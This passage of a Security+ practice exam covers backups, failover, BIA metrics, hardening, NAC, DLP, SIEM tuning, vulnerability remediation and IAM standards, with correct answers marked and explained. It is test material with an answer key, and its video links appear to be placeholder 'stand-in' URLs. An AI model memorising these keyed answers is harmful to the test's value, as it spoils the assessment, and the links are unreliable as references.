**Explanation:** Autoscaling adds instances when a metric such as CPU load crosses a threshold and removes them when demand drops, which keeps the service responsive during peaks without paying for idle capacity. A load balancer spreads requests across the instances that already exist, but it does not create or remove them.

Video: [Infrastructure Considerations](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/infrastructure-considerations-sy0-701/) (SY0-701 stand-in)

### 137. Objective 3.4: Backups

During a quarterly test, an administrator restores the customer database from last night's backup to an isolated server, and the files restore without errors. The test plan requires one more check before the test can be marked successful. What should that check confirm?

- A. The backup job log for that night shows no warnings
- B. The backup media is labeled with the correct date
- C. The application can open and use the restored data **(correct)**
- D. The restored files have the same names as the originals

**Explanation:** Restoration testing proves that backups can be turned back into working systems, so the test is complete only when the application can open and use the restored data, not when files copy back without errors. A backup job log with no warnings shows that the backup ran, but it does not prove that the data can be restored and used.

Video: [Backups](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/backups-sy0-701/) (SY0-701 stand-in)

### 138. Objective 3.4: Recovery Testing

A retailer connects its headquarters to two internet providers through separate routers. It wants to prove that if the primary link goes down, traffic moves to the secondary link on its own and store systems keep working. Which test should it schedule?

- A. Tabletop exercise
- B. Failover test **(correct)**
- C. Phishing simulation
- D. Backup restoration test

**Explanation:** A failover test confirms that redundant components take over when a primary component fails, ideally automatically and without users noticing, which is what taking down the primary link would show. A tabletop exercise walks through the plan in discussion only, so it would not prove that the routers move traffic on their own.

Video: [Recovery Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/recovery-testing-sy0-701/) (SY0-701 stand-in)

### 139. Objective 3.4: Power Resiliency

A small data center installs a diesel generator as its only backup power source. During a test, the utility feed is cut, and every server reboots even though the generator is carrying the load about a minute later. What would have prevented the reboots?

- A. A UPS to carry the load until the generator takes over **(correct)**
- B. A larger generator with more fuel capacity
- C. A second generator on the same transfer switch
- D. A surge protector on each server's power cord

**Explanation:** A generator needs time to start and stabilize, so a UPS supplies battery power during that gap and the servers never lose power; the generator then runs the load for as long as it has fuel. A larger generator would run longer, but it would start no faster, so the servers would still lose power during the gap.

Video: [Power Resiliency](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/power-resiliency-sy0-701/) (SY0-701 stand-in)

### 140. Objective 3.4: Business Impact Analysis

After an outage review, a clinic's leaders decide its scheduling system must be running again within four hours of a failure and must never lose more than 15 minutes of appointment changes. Which statement about the 15-minute limit is correct?

- A. It is the RPO, and it sets how fast the system must be restored
- B. It is the MTTR, and it sets how often data must be backed up
- C. It is the RPO, and it sets how often data must be backed up **(correct)**
- D. It is the RTO, and it sets how often data must be backed up

**Explanation:** The recovery point objective is the maximum acceptable data loss measured in time, so a 15-minute RPO means backups or replication must capture changes at least every 15 minutes. The recovery time objective is the four-hour limit on downtime, a separate requirement from how much data can be lost.

Video: [Business Impact Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/business-impact-analysis-sy0-701/) (SY0-701 stand-in)

### 141. Objective 3.4: Business Impact Analysis

A company is choosing between two switch models. Model A fails on average once every 50,000 hours of operation, and Model B once every 80,000 hours. The company also plans a support contract that delivers replacement parts within two hours. Which statement is correct?

- A. Model B has the higher MTTR, and the contract lowers MTBF
- B. Model A has the higher MTBF, and the contract lowers MTTR
- C. Model B has the higher MTBF, and the contract lowers MTTR **(correct)**
- D. Model B has the higher MTBF, and the contract raises MTBF

**Explanation:** Mean time between failures is the average operating time before a failure, so Model B's 80,000 hours is the higher MTBF and means fewer outages. Mean time to repair is the average time to restore a failed component, and faster parts delivery shortens it without changing how often the switch fails.

Video: [Business Impact Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/business-impact-analysis-sy0-701/) (SY0-701 stand-in)

### 142. Objective 3.4: Capacity Planning

A company will move 2,000 office employees to remote work next month. Its VPN concentrator is licensed for 600 simultaneous sessions, and three technicians staff its help desk. Which activity should come before the move?

- A. Capacity planning for the expected demand **(correct)**
- B. Failover testing of the VPN concentrator
- C. A business impact analysis of remote work
- D. A tabletop exercise for a VPN outage

**Explanation:** Capacity planning matches resources to expected demand, and both the concentrator's session limit and the help desk's staffing fall well short of 2,000 remote users. Failover testing shows whether a backup concentrator takes over when the primary fails, but it adds no capacity for the new demand.

Video: [Capacity Planning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/capacity-planning-sy0-701/) (SY0-701 stand-in)

## Domain 4: Security Operations

### 143. Objective 4.1: Hardening Techniques

A sales manager's laptop, which holds customer contracts, is stolen from a car while powered off. The thief removes the drive and connects it to another computer. Which hardening measure, applied in advance, would keep the contracts unreadable?

- A. A host-based firewall
- B. Current operating system patches
- C. Full disk encryption **(correct)**
- D. Removal of unneeded applications

**Explanation:** Full disk encryption protects every file on the drive at rest, so a drive moved to another computer cannot be read without the key. A host-based firewall filters network traffic to a running system; it does nothing for a drive that has been removed and read offline.

Video: [Hardening Techniques](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/hardening-techniques-sy0-701/) (SY0-701 stand-in)

### 144. Objective 4.1: Hardening Techniques

A security team wants software on each database server that watches for buffer overflow attempts and unexpected changes to system settings, and stops the offending process before the change completes. Which control fits this requirement?

- A. Full disk encryption
- B. Host-based firewall
- C. Host-based intrusion prevention system **(correct)**
- D. Network-based intrusion detection system

**Explanation:** A host-based intrusion prevention system runs on the server itself, where it can see process behavior such as buffer overflow attempts and changes to system settings, and it can block them. A network-based intrusion detection system sees only traffic on the wire and alerts without blocking, so it cannot stop a local change on the server.

Video: [Hardening Techniques](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/hardening-techniques-sy0-701/) (SY0-701 stand-in)

### 145. Objective 4.1: Mitigation Techniques

When an employee's laptop connects to the office network, a posture check finds that its antivirus signatures are six weeks old and two security patches are missing. What should the network access control system do with the laptop?

- A. Grant full access and send the employee a reminder email
- B. Place it on a quarantine VLAN with access only to update servers **(correct)**
- C. Erase the laptop remotely and reimage it from the baseline
- D. Disable the employee's directory account until IT reviews it

**Explanation:** Isolating a noncompliant device on a quarantine or remediation VLAN lets it reach only the servers it needs to update, and NAC checks it again once it is fixed. Granting full access defeats the purpose of the posture check, because the out-of-date laptop would sit on the same network as everything else.

Video: [Mitigation Techniques](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/mitigation-techniques-sy0-701/) (SY0-701 stand-in)

### 146. Objective 4.1: Segmentation and Access Control

A retailer runs its point-of-sale terminals, office PCs, and guest Wi-Fi on one flat network. Its PCI DSS assessor says every system on that network is in scope for the card data requirements. Which change would most reduce the number of systems in scope?

- A. Full disk encryption on every office PC
- B. Segmenting the card systems from the rest of the network **(correct)**
- C. Multifactor authentication for every network sign-in
- D. Antivirus on every point-of-sale terminal

**Explanation:** Segmentation isolates the systems that store, process, or transmit card data, so systems on other segments can fall outside the assessment when traffic between them is controlled. Encrypting office PCs or adding MFA improves security, but those systems stay on the same flat network and remain in scope.

Video: [Segmentation and Access Control](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/segmentation-and-access-control-sy0-701/) (SY0-701 stand-in)

### 147. Objective 4.1: Segmentation and Access Control

A company lets employees install most software they need, but attackers have recently used a specific free remote-access tool to control compromised workstations. The security team wants to stop that one tool from running while everything else keeps working. Which control should it use?

- A. Code signing for internal tools
- B. An application block list **(correct)**
- C. A sandbox for new software
- D. An application allow list

**Explanation:** A block list names specific applications that may not run and allows everything else, which matches a policy that targets one known tool. An application allow list would stop the remote-access tool too, but it would also block every program not on the approved list, which this company does not want.

Video: [Segmentation and Access Control](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/segmentation-and-access-control-sy0-701/) (SY0-701 stand-in)

### 148. Objective 4.1: Deception and Disruption

A company adds a dozen fictitious customers, each with a unique email address that no real person uses, to its customer database. Months later, one of those addresses starts receiving phishing messages. What did the fictitious records serve as?

- A. Honeynets
- B. Honeyfiles
- C. Honeypots
- D. Honeytokens **(correct)**

**Explanation:** Honeytokens are traceable fake data, such as made-up database records or email addresses, that reveal when data has leaked and often where it came from. A honeyfile is a decoy file that raises an alert when someone opens it; these decoys are records inside a live database, and the leak showed up when someone outside the company used them.

Video: [Deception and Disruption](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/deception-and-disruption-sy0-701/) (SY0-701 stand-in)

### 149. Objective 4.1: Endpoint Security

A company already runs EDR on its laptops. Analysts now want one platform that correlates endpoint activity with email, network, and cloud telemetry, so a phishing message, a malicious login, and an infected laptop appear as a single incident. Which solution fits?

- A. Signature-based antivirus
- B. Host-based intrusion prevention
- C. Endpoint detection and response
- D. Extended detection and response **(correct)**

**Explanation:** Extended detection and response builds on EDR by correlating data from endpoints, email, network, and cloud sources, which reduces false alarms and speeds up investigations. Endpoint detection and response is what the company already has; it watches individual hosts closely but does not join their activity with the other sources.

Video: [Endpoint Security](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/endpoint-security-sy0-701/) (SY0-701 stand-in)

### 150. Objective 4.1: Wireless Security Settings

A company enables 802.1X on its wired network. When a laptop connects, the switch blocks all of its traffic except sign-in messages, forwards its credentials to an AAA server, and opens the port only after that server approves. Which 802.1X role does the switch play?

- A. Supplicant
- B. Authenticator **(correct)**
- C. Authentication server
- D. Identity provider

**Explanation:** In 802.1X, the switch or wireless access point is the authenticator: it controls the port and relays credentials between the device and the AAA server. The supplicant is the software on the laptop that requests access, and the authentication server is the AAA server that makes the decision.

Video: [Wireless Security Settings](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/wireless-security-settings-sy0-701/) (SY0-701 stand-in)

### 151. Objective 4.1: Monitoring Data

A clinic wants to stop staff from copying files that contain patient record numbers to USB drives, while still letting them copy other files. Which solution meets this requirement?

- A. Endpoint DLP on each workstation **(correct)**
- B. Network DLP at the internet gateway
- C. Blocking all USB storage devices
- D. Full disk encryption on each workstation

**Explanation:** Endpoint DLP runs on the device, where it can inspect files as they are written to removable media and block only those that match sensitive patterns. Network DLP at the internet gateway sees data that crosses the network, so it never inspects a file copied straight to a USB drive.

Video: [Monitoring Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/monitoring-data-sy0-701/) (SY0-701 stand-in)

### 152. Objective 4.1: Web Filtering

Most of a company's employees work remotely and connect to the office VPN only when they need an internal application. The company must apply its web content rules to their laptops wherever they browse. Which approach fits best?

- A. Agent-based filtering on every device **(correct)**
- B. A web application firewall for the website
- C. URL categories on the office firewall
- D. A forward proxy at the head office

**Explanation:** A content filtering agent applies policy on the device itself and is managed from a central console, so the rules follow the laptop to home and hotel networks. A forward proxy at the head office filters only traffic that passes through it, which misses most of these users' browsing.

Video: [Web Filtering](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/web-filtering-sy0-701/) (SY0-701 stand-in)

### 153. Objective 4.1: Email Security

A bank publishes SPF and DKIM records, yet customers still receive messages that fake its domain, because receiving servers handle failed checks in different ways. The bank wants receivers to reject failing messages and send it reports about them. What should it publish?

- A. An S/MIME certificate
- B. A new DKIM signing key
- C. A DMARC record **(correct)**
- D. A stricter SPF record

**Explanation:** DMARC tells receiving servers what to do with messages that fail SPF or DKIM checks, such as quarantine or reject them, and where to send reports about them. A stricter SPF record still leaves the handling of failures up to each receiver and does not produce any reports for the bank.

Video: [Email Security](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/email-security-sy0-701/) (SY0-701 stand-in)

### 154. Objective 4.1: Firewall Types

A company's firewall allows outbound TCP port 443 for web browsing. Employees have started using an unapproved file-sharing tool that sends its traffic over the same port. How can the firewall block the tool without blocking web browsing?

- A. Filter at Layer 7 to identify the application **(correct)**
- B. Enable stateless filtering on the outbound rules
- C. Block the source IP addresses of the employees
- D. Add a Layer 4 rule that denies TCP port 443

**Explanation:** Layer 7 filtering examines the application data inside the traffic, so the firewall can tell the file-sharing tool apart from web browsing on the same port. A Layer 4 rule sees only addresses and ports, so denying TCP port 443 would block all web browsing along with the tool.

Video: [Firewall Types](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/firewall-types-sy0-701/) (SY0-701 stand-in)

### 155. Objective 4.2: Asset Management

A marketing team buys a cloud file-sharing service with a company credit card and uploads customer lists to it. The security team learns of the service only when a customer complains about a data exposure. Which asset management practice would most likely have prevented this?

- A. Tagging hardware assets with tracking labels
- B. Scanning the internal network for unknown devices
- C. Requiring purchases to go through the procurement process **(correct)**
- D. Assigning each laptop to a named employee

**Explanation:** A formal procurement process routes purchases, including software and cloud services, through approved channels where security can review the vendor before any data is shared. Scanning the internal network finds unknown devices on company infrastructure, but a cloud service bought with a credit card runs outside that network and would not appear.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 156. Objective 4.2: Asset Management

When employees leave a company, IT often cannot tell which laptops, phones, and hardware tokens each person was given, so some devices are never returned. Which practice would close this gap?

- A. Enumerating the components inside each device
- B. Recording each asset's assignment to a named user **(correct)**
- C. Sanitizing devices before they are reissued
- D. Classifying assets by hardware type

**Explanation:** Assignment records which person holds each asset, so offboarding can produce an exact list of devices to collect and accountability is clear. Enumeration lists the parts inside a device, such as its CPU, memory, and drives; it does not record who the device was given to.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 157. Objective 4.2: Asset Management

A storage vendor warns that one model of solid-state drive can fail and corrupt data, and it asks customers to replace it. The IT team must find every laptop and server in its fleet that contains that model. Which asset tracking capability makes this quick?

- A. Asset tags on the outside of each device
- B. Enumeration of each device's components **(correct)**
- C. A classification of devices by type
- D. Assignment of each device to an owner

**Explanation:** Enumeration breaks each asset down into its individual components, such as the CPU, memory, and storage drives, so the team can search the inventory for one drive model. Classifying devices by type shows which assets are laptops or servers, but not which drive each one contains.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 158. Objective 4.2: Asset Management

A school district plans to donate its old laptops, with their hard drives, to a local charity. The drives must stay usable, but none of the district's data can be recoverable from them. Which disposal method should the district use?

- A. Perform a quick format of each drive
- B. Sanitize the drives with a secure overwrite **(correct)**
- C. Shred the drives and obtain a certificate
- D. Degauss the drives before donating them

**Explanation:** Sanitization, such as a secure overwrite or secure erase, removes the data while leaving the drive working, so the laptops can be reused. Degaussing erases a hard drive's magnetic data but also leaves the drive unable to function, which defeats the purpose of donating it.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 159. Objective 4.2: Asset Management

An IT team is decommissioning a file server and plans to wipe its drives the next day. A records manager points out that the server holds invoices the company must keep for seven years under tax law. What should the team do before wiping the drives?

- A. Move the invoices to storage that meets the retention period **(correct)**
- B. Encrypt the drives so the invoices cannot be read
- C. Delete the invoices and note the date in the asset record
- D. Shred the drives and obtain a certificate of destruction

**Explanation:** Data retention requirements still apply when hardware is retired, so records that must be kept are moved to retained storage before the old media is sanitized or destroyed. A certificate of destruction proves the drives were destroyed, which here would document the loss of records the company was required to keep.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 160. Objective 4.3: Vulnerability Scanning

Before a new feature is compiled, a developer runs a tool that reads the source code and flags a call to an unsafe string function that could lead to a buffer overflow. Which identification method is this?

- A. Fuzzing of the compiled code
- B. A vulnerability scan of the build server
- C. A penetration test
- D. Static code analysis **(correct)**

**Explanation:** Static code analysis, also called SAST, reviews source code without running it and finds flaws such as unsafe functions, injection points, and buffer overflows early in development. Fuzzing is dynamic analysis: it sends random or malformed input to a running application, which cannot happen before the code is compiled.

Video: [Vulnerability Scanning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-scanning-sy0-701/) (SY0-701 stand-in)

### 161. Objective 4.3: Vulnerability Scanning

A hospital wants a weekly check of its servers for missing patches, open ports, and known vulnerabilities. The servers run patient systems, so nothing may attempt to exploit a flaw during the check. Which identification method fits?

- A. Dynamic analysis with fuzzing
- B. A bounty program
- C. Vulnerability scanning **(correct)**
- D. Penetration testing

**Explanation:** A vulnerability scan looks for signs that a system may be vulnerable, such as missing patches and open ports, without attacking it, so it is safe to run on a regular schedule. A penetration test goes further and uses exploits to prove a flaw is real, which the hospital has ruled out for these servers.

Video: [Vulnerability Scanning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-scanning-sy0-701/) (SY0-701 stand-in)

### 162. Objective 4.3: Analyzing Vulnerabilities

A scan reports two high-severity findings. One can be exploited only by someone with physical access to a server in a locked, badge-controlled data center. The other can be exploited remotely on the company's internet-facing VPN gateway. How should the team prioritize them?

- A. Fix the VPN gateway first, because remote attackers can reach it **(correct)**
- B. Fix neither yet, because high-severity findings are often inaccurate
- C. Fix the data center server first, because physical attacks cause more damage
- D. Fix both at the same time, because their severity ratings match

**Explanation:** Severity assessment considers how exposed each vulnerable system is, and a flaw that anyone on the internet can reach is far more likely to be exploited than one behind physical access controls. Matching severity ratings describe the flaws in general; they do not account for the badge-controlled data center that already limits who can reach the server.

Video: [Analyzing Vulnerabilities](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/)

### 163. Objective 4.3: Penetration Testing

A penetration test report shows that testers combined a medium-severity web server misconfiguration with a reused service account password to gain domain administrator access. The scanner had rated each finding separately as medium. How should the team treat these findings?

- A. Raise their priority, because the results proved they lead to full compromise **(correct)**
- B. Keep them at medium, because the scanner's ratings are the official severity
- C. Close them, because the testers already reported them to the vendor
- D. Lower their priority, because testers used techniques real attackers avoid

**Explanation:** A penetration test report shows what an attacker can do in practice, and findings that chain together into domain administrator access deserve a higher priority than their individual ratings suggest. Keeping them at medium ignores the test's evidence that the combination is a direct path to full compromise.

Video: [Penetration Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/) (SY0-701 stand-in)

### 164. Objective 4.3: Penetration Testing

A software company wants independent security researchers around the world to keep testing its public web application, and it will pay a reward for each valid, previously unknown vulnerability they report. What should the company set up?

- A. A responsible disclosure policy
- B. A penetration test engagement
- C. A vulnerability scanning schedule
- D. A bounty program **(correct)**

**Explanation:** A bounty program pays researchers for valid vulnerability reports, which keeps many independent testers looking at the application over time. A responsible disclosure policy tells researchers how to report a flaw and how long to wait before publishing, but on its own it offers no payment.

Video: [Penetration Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/) (SY0-701 stand-in)

### 165. Objective 4.3: Penetration Testing

A router manufacturer posts a page that explains how outside researchers should report security flaws, promises not to take legal action over good-faith reports, and asks researchers to wait 90 days before publishing details. The page states that reports are not paid. What has the manufacturer published?

- A. An acceptable use policy
- B. A responsible disclosure policy **(correct)**
- C. Rules of engagement
- D. A bounty program

**Explanation:** A responsible disclosure policy gives outside researchers a safe, agreed way to report vulnerabilities and gives the vendor time to fix them before the details become public. A bounty program also accepts outside reports, but its defining feature is a reward for valid findings, which this manufacturer does not offer.

Video: [Penetration Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/) (SY0-701 stand-in)

### 166. Objective 4.3: Vulnerability Remediation

A scan finds a critical vulnerability in the remote management service of a file server. The vendor says a patch will be ready in six weeks, and administrators rarely use the service. What should the team do in the meantime?

- A. Keep the service running and wait for the patch
- B. Mark the finding as low severity until a fix exists
- C. Turn off that service until the patch is released **(correct)**
- D. Change the server's IP address to hide it from scanners

**Explanation:** When a patch is not yet available, a compensating control such as disabling the vulnerable service removes the exposure until the fix can be applied, and here the service is rarely needed anyway. Waiting for the patch leaves a critical, reachable flaw in place for six weeks with nothing reducing the risk.

Video: [Vulnerability Remediation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-remediation-sy0-701/) (SY0-701 stand-in)

### 167. Objective 4.3: Vulnerability Remediation

An administrator deploys a patch to 40 web servers, and the patch management console reports success on all of them. A follow-up vulnerability scan still detects the flaw on six servers. What should the team conclude about those six?

- A. They are not remediated until a scan confirms the fix **(correct)**
- B. They are remediated, because the console reported success
- C. They should be removed from future vulnerability scans
- D. They need no action, because 34 of 40 is an acceptable rate

**Explanation:** Verification confirms that remediation worked, and a follow-up scan that still finds the flaw shows the fix did not take effect on those servers, perhaps because a service was not restarted. A success message from the patch console shows only that the installation ran; it does not prove the vulnerability is gone.

Video: [Vulnerability Remediation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-remediation-sy0-701/) (SY0-701 stand-in)

### 168. Objective 4.3: Vulnerability Remediation

The security team prepares a monthly vulnerability report for senior leadership, who want to know whether the remediation program is keeping up. Which content best serves this audience?

- A. The full raw output of every scan run during the month
- B. Open findings by severity and how long each has been open **(correct)**
- C. Proof-of-concept exploit code for each open vulnerability
- D. The configuration files of every server that was scanned

**Explanation:** Internal reporting for leadership summarizes the state of the program, and open findings grouped by severity and age show whether fixes keep pace with new discoveries. The full raw output of every scan is too detailed for leaders to act on; it suits the analysts and administrators who carry out the remediation.

Video: [Vulnerability Remediation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-remediation-sy0-701/) (SY0-701 stand-in)

### 169. Objective 4.4: Security Monitoring

After a breach, investigators find that the attacker deleted the security logs on each compromised server before leaving. The company wants future evidence to survive this kind of cleanup. What should it implement?

- A. Run a weekly vulnerability scan on every server
- B. Increase the size of each server's local log files
- C. Enable full disk encryption on each server
- D. Forward logs as they are written to a central SIEM **(correct)**

**Explanation:** Log aggregation sends events to a central SIEM as they happen, so an attacker who wipes a server's local logs cannot remove the copies already collected. Larger local log files keep more history on the server, but the attacker can still delete them along with everything else stored there.

Video: [Security Monitoring](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/) (SY0-701 stand-in)

### 170. Objective 4.4: Security Monitoring

A SIEM rule alerts when an account has more than 100 failed logins in one minute. A review shows that an attacker tried about 20 passwords a minute against several accounts for hours, and no alert fired. Which change would let the SIEM detect similar attacks in the future?

- A. Archive the authentication logs for a longer period
- B. Add the attacker's IP address to the firewall block list
- C. Tune the threshold and time window to catch slower attempts **(correct)**
- D. Send all existing alerts to the help desk instead of the SOC

**Explanation:** Alert tuning adjusts thresholds and conditions so rules match real attack patterns, and lowering the count or lengthening the time window would catch this slower attack. Blocking the attacker's IP address stops this one source, but the rule would stay silent when the next attacker uses the same slow pace.

Video: [Security Monitoring](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/) (SY0-701 stand-in)

### 171. Objective 4.4: Security Monitoring

The SIEM alerts that a workstation in the accounting department is contacting a known command-and-control server every few minutes. An analyst confirms the traffic is real. What is the most appropriate immediate response?

- A. Run a full antivirus scan while the computer stays online
- B. Open a ticket to reimage the computer next week
- C. Reset the passwords of everyone in accounting
- D. Quarantine the computer from the network **(correct)**

**Explanation:** Quarantining the workstation cuts off its connection to the attacker and stops the infection from spreading while the team investigates. Resetting passwords, scanning the machine while it stays online, or waiting for a scheduled reimage all leave the infected computer in contact with the command-and-control server.

Video: [Security Monitoring](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/) (SY0-701 stand-in)

### 172. Objective 4.4: Security Monitoring

Ransomware encrypted a file server at 2 a.m., and the security team learned of it at 9 a.m. from the SIEM's daily summary report. The SIEM had logged the suspicious activity as it happened. What change would most shorten the response time?

- A. Extend how long the SIEM archives raw log data
- B. Generate the summary report twice a day instead of once
- C. Add a dashboard to the security team's office display
- D. Configure real-time alerts that notify the on-call analyst **(correct)**

**Explanation:** Alerting notifies people as soon as a rule matches, by text message, email, or an alarm in the SOC, so the on-call analyst could have acted within minutes. A dashboard shows the current state only to someone looking at it, and nobody was watching the office display at 2 a.m.

Video: [Security Monitoring](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/) (SY0-701 stand-in)

### 173. Objective 4.4: Security Tools

A company uses scanning and patching tools from three vendors, and each describes the same vulnerabilities and configuration checks in its own format, so results cannot be compared or acted on automatically. Which standard gives these tools a common language?

- A. SNMP
- B. NetFlow
- C. Syslog
- D. SCAP **(correct)**

**Explanation:** SCAP is a NIST-maintained set of standards that lets security tools describe vulnerabilities and configuration checks the same way, so findings can be shared and remediated automatically across products. SNMP is a standard protocol as well, but it collects status information from network devices and does not describe vulnerabilities or configuration checks.

Video: [Security Tools](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-tools-sy0-701/) (SY0-701 stand-in)

### 174. Objective 4.4: Security Tools

A lab runs instrument controllers that are supported by their vendor only if no third-party software is installed on them. The security team still needs to check their configurations and patch levels. Which approach fits?

- A. A persistent agent installed on each controller
- B. Agentless checks that leave nothing on the controllers **(correct)**
- C. Endpoint DLP with a local inspection agent
- D. Antivirus with daily signature updates

**Explanation:** Agentless monitoring checks a system without leaving permanent software on it, which keeps the controllers within the vendor's support terms while still gathering configuration and patch data. A persistent agent would collect the same data continuously, but installing it is exactly what the vendor prohibits.

Video: [Security Tools](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-tools-sy0-701/) (SY0-701 stand-in)

### 175. Objective 4.4: Security Tools

A network management system polls each switch every five minutes, so a failed power supply can go unnoticed for several minutes. The team wants immediate notice without increasing polling traffic. What should it configure?

- A. SNMP traps sent from the switches to the manager **(correct)**
- B. A shorter SNMP polling interval of ten seconds
- C. NetFlow export from each switch to a collector
- D. Port mirroring of switch traffic to a sensor

**Explanation:** An SNMP trap is a message the device sends on its own, over UDP port 162, as soon as a threshold or fault occurs, so the manager learns of the failure right away. A shorter polling interval would detect the problem sooner, but only by adding the extra polling traffic the team wants to avoid.

Video: [Security Tools](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-tools-sy0-701/) (SY0-701 stand-in)

### 176. Objective 4.4: Security Tools

A network team wants daily figures showing which hosts and applications use the most bandwidth on the company's internet link, so it can spot sudden changes from the usual pattern. The data must come from the edge routers without capturing packet contents. Which protocol fits?

- A. SNMP
- B. Syslog
- C. SCAP
- D. NetFlow **(correct)**

**Explanation:** NetFlow summarizes each traffic flow, including its source, destination, ports, and byte counts, which shows who and what is using the link without storing packet contents. SNMP can report how busy each router interface is, but not which hosts or applications produced the traffic.

Video: [Security Tools](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-tools-sy0-701/) (SY0-701 stand-in)

### 177. Objective 4.4: Log Data

A NetFlow record shows that a workstation sent a 2 MB HTTP request to an unfamiliar server, and a network sensor saved a full capture of that session. The analyst needs to see exactly what data the request contained. Which tool should the analyst use?

- A. A vulnerability scanner
- B. A packet analyzer **(correct)**
- C. A NetFlow collector
- D. An SNMP manager

**Explanation:** A packet analyzer such as Wireshark decodes a captured session layer by layer, so the analyst can read the HTTP request and the data it carried. A NetFlow collector stores only flow summaries, such as addresses, ports, and byte counts, so it shows that the transfer happened but not what was sent.

Video: [Log Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/) (SY0-701 stand-in)

### 178. Objective 4.5: Identity and Access Management

A contractor's engagement with a company ended on Friday. On the following Tuesday, file server logs show the contractor's account downloading project files from a home IP address. Which identity and access management process failed?

- A. Deprovisioning **(correct)**
- B. Provisioning
- C. Identity proofing
- D. Federation

**Explanation:** Deprovisioning disables or removes an account and its access when the person no longer needs it, which should have happened when the engagement ended. Provisioning is the opposite step, creating the account and granting access when someone starts work, so it does not take access away at the end.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 179. Objective 4.5: Identity and Access Management

A company hires developers in other countries whom it never meets in person. Before the onboarding system creates each new hire's account, an HR specialist holds a video call in which the new hire shows a government-issued photo ID that must match the HR record. Which IAM practice is the specialist performing?

- A. Permission assignment
- B. Identity proofing **(correct)**
- C. Account provisioning
- D. Federation

**Explanation:** Identity proofing confirms that people are who they claim to be, for example by checking a government ID against known records, before an account is issued to them. Account provisioning creates the account and grants access, and it follows the proofing step rather than replacing it.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 180. Objective 4.5: Identity and Access Management

Hospital staff sign in once to the hospital's identity provider and then open a cloud-based scheduling service without signing in again. Behind the scenes, the identity provider sends the service a digitally signed XML assertion that names the user. Which standard is in use?

- A. OAuth
- B. SAML **(correct)**
- C. LDAP
- D. Kerberos

**Explanation:** SAML lets an identity provider vouch for a user to a separate service provider with signed XML assertions, a common way to deliver single sign-on to cloud applications. OAuth is built for authorization, letting an application reach resources on a user's behalf with access tokens, and it does not identify the user with XML assertions.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 181. Objective 4.5: Identity and Access Management

A project management tool asks permission to read employees' calendars in the company's cloud email service. When an employee clicks Allow, the email service gives the tool a token limited to reading calendars, and the tool never sees the employee's password. Which framework provides this?

- A. Kerberos
- B. OAuth **(correct)**
- C. SAML
- D. LDAP

**Explanation:** OAuth is an authorization framework: the user approves a limited scope, and the service issues an access token so a third-party application can act on the user's behalf without the user's password. SAML exchanges signed assertions to authenticate a user for single sign-on, and it does not grant an application scoped access to the user's data.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 182. Objective 4.5: Access Controls

At a defense agency, every file carries a classification label such as Secret or Top Secret, and every employee has a clearance level set by the security office. An employee who owns a Secret file cannot let a coworker without Secret clearance open it. Which access control model is in use?

- A. Discretionary access control
- B. Role-based access control
- C. Rule-based access control
- D. Mandatory access control **(correct)**

